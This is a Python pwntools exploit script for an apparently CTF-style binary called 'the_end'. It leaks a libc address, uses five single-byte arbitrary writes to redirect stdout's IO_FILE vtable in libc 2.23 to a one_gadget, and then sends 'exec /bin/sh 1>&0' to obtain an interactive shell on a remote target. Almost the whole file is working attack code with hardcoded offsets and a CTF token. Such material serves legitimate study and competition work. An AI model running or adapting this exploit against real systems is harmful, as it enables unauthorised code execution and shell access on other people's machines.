#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
================================================================================
Exploit for 'the_end' Binary - IO_FILE Vtable Hijacking
================================================================================

Binary Analysis:
    - Architecture: x86-64, Little Endian
    - Security: PIE enabled, Partial RELRO, No Stack Canary, NX enabled
    - Vulnerability: Arbitrary write (5 bytes, 1 byte each)

Vulnerability Details:
    The program performs the following operations:
    1. Calls sleep(0) - which returns immediately
    2. Leaks the address of sleep() from GOT
    3. Closes stdout (fd=1) and stderr (fd=2)
    4. Loops 5 times: reads an address (8 bytes), then writes 1 byte to that address
    5. Calls exit(1337)

Exploitation Strategy:
    Since we can only write 5 bytes total (1 byte per iteration), we use a
    technique called "IO_FILE vtable hijacking" which works on libc 2.23
    (no vtable pointer validation).

    The attack:
    1. Calculate libc base from leaked sleep address
    2. Modify stdout's vtable pointer to point to a fake vtable in libc
    3. Modify the __overflow function pointer in the fake vtable to one_gadget
    4. When exit() is called, it flushes stdout, triggering our one_gadget

Author: AI Security Analysis
Date: 2024
================================================================================
"""

from pwn import *
import argparse

# Configure pwntools
context.log_level = 'info'
context.arch = 'amd64'
context.os = 'linux'

# ============================================================
# Configuration
# ============================================================

class Config:
    # Remote server settings (modify for actual target)
    REMOTE_HOST = '127.0.0.1'
    REMOTE_PORT = 1234

    # CTF token (if required)
    TOKEN = 'RyyWrOLHepeGXDy6g9gJ5PnXsBfxQ5uU'

    # Libc offsets for libc-2.23.so
    # These may need adjustment based on exact libc version
    LIBC_OFFSETS = {
        'sleep': 0xf44c0,
        'one_gadget': 0xf02b0,      # execve("/bin/sh", rsp+0x30, environ)
                                    # constraints: rsp & 0xf == 0, rcx == NULL
        'stdout_vtable_ptr': 0x3c56f8,  # Address of stdout's vtable pointer
        'fake_vtable_base': 0x3c5588,   # Location of fake vtable in libc
        'target_write_addr': 0x3c55e0,  # Address to overwrite with one_gadget
    }


# ============================================================
# Exploit Class
# ============================================================

class TheEndExploit:
    """
    Exploit class for the_end binary vulnerability.

    The vulnerability allows arbitrary memory write with severe limitations:
    - Only 5 write operations
    - Only 1 byte per operation
    - stdout/stderr are closed (no output after leak)

    We overcome these by:
    - Using partial overwrites (only modifying necessary bytes)
    - Targeting IO_FILE vtable for code execution
    """

    def __init__(self, target_host=None, target_port=None, libc_path=None):
        self.host = target_host or Config.REMOTE_HOST
        self.port = target_port or Config.REMOTE_PORT
        self.libc_path = libc_path
        self.libc = None
        self.p = None
        self.libc_base = None

    def load_libc(self):
        """Load libc ELF for symbol resolution."""
        if self.libc_path:
            self.libc = ELF(self.libc_path)
        else:
            # Use default libc-2.23.so in current directory
            try:
                self.libc = ELF('./libc-2.23.so')
            except:
                # Fallback to system libc with hardcoded offsets
                log.warning("Using hardcoded offsets for libc-2.23")
                self.libc = None

    def connect(self, use_remote=True):
        """Establish connection to target."""
        if use_remote:
            self.p = remote(self.host, self.port)
        else:
            self.p = process('./the_end')

    def parse_leak(self, data):
        """
        Parse the leaked sleep address from program output.

        Expected format: "here is a gift 0x7f..., good luck ;)"
        """
        try:
            # Extract hex address from the leak
            leak_str = data.split(b'here is a gift ')[1].split(b',')[0]
            sleep_addr = int(leak_str, 16)
            log.success(f"Leaked sleep() address: {hex(sleep_addr)}")
            return sleep_addr
        except Exception as e:
            log.error(f"Failed to parse leak: {e}")
            return None

    def calculate_libc_base(self, sleep_addr):
        """Calculate libc base address from leaked sleep address."""
        if self.libc:
            self.libc_base = sleep_addr - self.libc.symbols['sleep']
        else:
            self.libc_base = sleep_addr - Config.LIBC_OFFSETS['sleep']

        log.success(f"Calculated libc base: {hex(self.libc_base)}")
        return self.libc_base

    def get_target_addresses(self):
        """
        Calculate all target addresses for the exploit.

        Returns:
            dict: Dictionary containing all necessary addresses
        """
        if self.libc:
            offsets = {
                'one_gadget': self.libc_base + Config.LIBC_OFFSETS['one_gadget'],
                'stdout_vtable_ptr': self.libc_base + Config.LIBC_OFFSETS['stdout_vtable_ptr'],
                'fake_vtable_base': self.libc_base + Config.LIBC_OFFSETS['fake_vtable_base'],
                'target_write_addr': self.libc_base + Config.LIBC_OFFSETS['target_write_addr'],
            }
        else:
            offsets = {
                'one_gadget': self.libc_base + Config.LIBC_OFFSETS['one_gadget'],
                'stdout_vtable_ptr': self.libc_base + Config.LIBC_OFFSETS['stdout_vtable_ptr'],
                'fake_vtable_base': self.libc_base + Config.LIBC_OFFSETS['fake_vtable_base'],
                'target_write_addr': self.libc_base + Config.LIBC_OFFSETS['target_write_addr'],
            }

        log.info(f"One gadget: {hex(offsets['one_gadget'])}")
        log.info(f"Stdout vtable ptr: {hex(offsets['stdout_vtable_ptr'])}")
        log.info(f"Fake vtable base: {hex(offsets['fake_vtable_base'])}")
        log.info(f"Target write addr: {hex(offsets['target_write_addr'])}")

        return offsets

    def write_byte(self, address, byte_value):
        """
        Perform a single arbitrary write operation.

        The program reads 8 bytes (address) then 1 byte (value to write).
        """
        self.p.send(p64(address))
        self.p.send(p8(byte_value))

    def partial_write(self, address, value, num_bytes):
        """
        Perform partial overwrite of a value at given address.

        Args:
            address: Target address to write to
            value: 8-byte value to write (only lower num_bytes will be written)
            num_bytes: Number of bytes to write (1-5)
        """
        for i in range(num_bytes):
            byte_val = (value >> (i * 8)) & 0xff
            self.write_byte(address + i, byte_val)
            log.debug(f"Wrote byte {i}: {hex(byte_val)} to {hex(address + i)}")

    def exploit(self):
        """
        Execute the main exploit.

        Strategy:
        1. Receive the sleep address leak
        2. Calculate libc base
        3. Modify stdout's vtable pointer (2 bytes needed for offset within libc)
        4. Modify target address with one_gadget address (3 bytes)
        5. Trigger shell by sending command

        Total bytes needed: 2 + 3 = 5 bytes (exactly our limit)
        """
        # Step 1: Receive and parse the leak
        leak_data = self.p.recvuntil(b'good luck', drop=True)
        sleep_addr = self.parse_leak(leak_data)

        if not sleep_addr:
            log.error("Failed to get leak, aborting")
            return False

        # Step 2: Calculate libc base
        self.calculate_libc_base(sleep_addr)

        # Step 3: Get target addresses
        addrs = self.get_target_addresses()

        # Step 4: Modify stdout vtable pointer
        # We need to change it from the original vtable to our fake vtable
        # The difference is small (within libc), so we only need 2 bytes
        log.info("Overwriting stdout vtable pointer...")

        # Write the lower 2 bytes of fake_vtable_base to stdout_vtable_ptr
        fake_vtable_low = addrs['fake_vtable_base'] & 0xffff
        for i in range(2):
            byte_val = (fake_vtable_low >> (i * 8)) & 0xff
            self.write_byte(addrs['stdout_vtable_ptr'] + i, byte_val)

        # Step 5: Write one_gadget address to target location
        # We need 3 bytes for the one_gadget address offset within libc
        log.info("Writing one_gadget address to fake vtable...")

        one_gadget_low = addrs['one_gadget'] & 0xffffff
        for i in range(3):
            byte_val = (one_gadget_low >> (i * 8)) & 0xff
            self.write_byte(addrs['target_write_addr'] + i, byte_val)

        log.success("Exploit payload sent!")

        # Step 6: Try to get shell
        # Since stdout is closed, we need to redirect stdin
        sleep(0.5)
        self.p.sendline(b"exec /bin/sh 1>&0")

        return True

    def interactive(self):
        """Enter interactive mode with the shell."""
        log.info("Entering interactive mode...")
        self.p.interactive()

    def run(self, use_remote=True):
        """Main entry point to run the exploit."""
        try:
            self.load_libc()
            self.connect(use_remote)
            self.exploit()
            self.interactive()
        except Exception as e:
            log.error(f"Exploit failed: {e}")
            raise


# ============================================================
# Main Entry Point
# ============================================================

def main():
    parser = argparse.ArgumentParser(
        description='Exploit for the_end binary - IO_FILE Vtable Hijacking'
    )
    parser.add_argument(
        '--host', '-H',
        default=Config.REMOTE_HOST,
        help='Target host (default: 127.0.0.1)'
    )
    parser.add_argument(
        '--port', '-p',
        type=int,
        default=Config.REMOTE_PORT,
        help='Target port (default: 1234)'
    )
    parser.add_argument(
        '--libc', '-l',
        help='Path to libc.so.6'
    )
    parser.add_argument(
        '--local',
        action='store_true',
        help='Run locally instead of remote'
    )
    parser.add_argument(
        '--debug',
        action='store_true',
        help='Enable debug output'
    )

    args = parser.parse_args()

    if args.debug:
        context.log_level = 'debug'

    exploit = TheEndExploit(
        target_host=args.host,
        target_port=args.port,
        libc_path=args.libc
    )

    exploit.run(use_remote=not args.local)


if __name__ == '__main__':
    main()
